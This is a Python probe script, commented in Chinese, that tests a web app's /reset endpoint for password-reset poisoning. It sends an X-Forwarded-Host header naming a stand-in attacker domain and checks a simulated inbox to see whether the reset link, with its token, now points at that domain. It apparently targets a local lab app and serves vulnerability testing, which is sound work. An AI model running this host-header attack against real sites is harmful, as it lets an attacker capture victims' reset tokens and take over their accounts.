#!/usr/bin/env python3
"""
reset_probe.py -u http://127.0.0.1:18087 [--user alice] [--out out-reset]

密码重置投毒探测（stdlib only）：/reset 的重置链接 host 取自 X-Forwarded-Host。
用攻击者域投毒后，从模拟收件箱 /inbox/<user> 读链接——若链接指向攻击者域，
则受害者的重置 token 会被送到攻击者（token 已进入攻击者可读的链接）。
基线：不带投毒头时链接指向本站。
"""
import argparse, http.client, json, os, sys, urllib.parse


def req(host, port, method, path, body=None, headers=None):
    conn = http.client.HTTPConnection(host, port, timeout=10)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        r = conn.getresponse()
        return r.status, r.read().decode("utf-8", "ignore")
    finally:
        conn.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("--user", default="alice")
    ap.add_argument("--attacker-host", default="evil-reset.test")
    ap.add_argument("--out", default="out-reset")
    args = ap.parse_args()
    u = urllib.parse.urlparse(args.url if "//" in args.url else "http://" + args.url)
    host, port = u.hostname or "127.0.0.1", u.port or 80
    form = urllib.parse.urlencode({"user": args.user})
    hdrs = {"Content-Type": "application/x-www-form-urlencoded"}
    findings = []

    # 基线：无投毒头 → 链接指向原站
    st, _ = req(host, port, "POST", "/reset", body=form, headers=hdrs)
    st2, body2 = req(host, port, "GET", "/inbox/" + args.user)
    link0 = json.loads(body2 or "{}").get("reset_link", "")
    findings.append({"check": "基线：链接指向原站", "verdict": "HIT" if (st == 200 and args.attacker_host not in link0) else "MISS",
                     "evidence": link0[:100] or ("status=" + str(st))})

    # 投毒：X-Forwarded-Host → 链接 host 被替换
    st, _ = req(host, port, "POST", "/reset", body=form,
                headers=dict(hdrs, **{"X-Forwarded-Host": args.attacker_host}))
    st2, body2 = req(host, port, "GET", "/inbox/" + args.user)
    link1 = json.loads(body2 or "{}").get("reset_link", "")
    poisoned = args.attacker_host in link1
    findings.append({"check": "X-Forwarded-Host 投毒链接", "verdict": "HIT" if poisoned else "MISS",
                     "evidence": link1[:100]})
    findings.append({"check": "token 进入攻击者可读链接", "verdict": "HIT" if (poisoned and "token=" in link1) else "MISS",
                     "evidence": link1[:120]})

    hits = sum(1 for f in findings if f["verdict"] == "HIT")
    os.makedirs(args.out, exist_ok=True)
    with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as f:
        json.dump({"target": args.url, "findings": findings, "hits": hits}, f, ensure_ascii=False, indent=1)
    for f in findings:
        print(f["verdict"] + " " + f["check"] + " - " + f["evidence"])
    print("SUMMARY hits=%d/%d" % (hits, len(findings)))
    return 0 if hits >= 3 else 1


if __name__ == "__main__":
    sys.exit(main())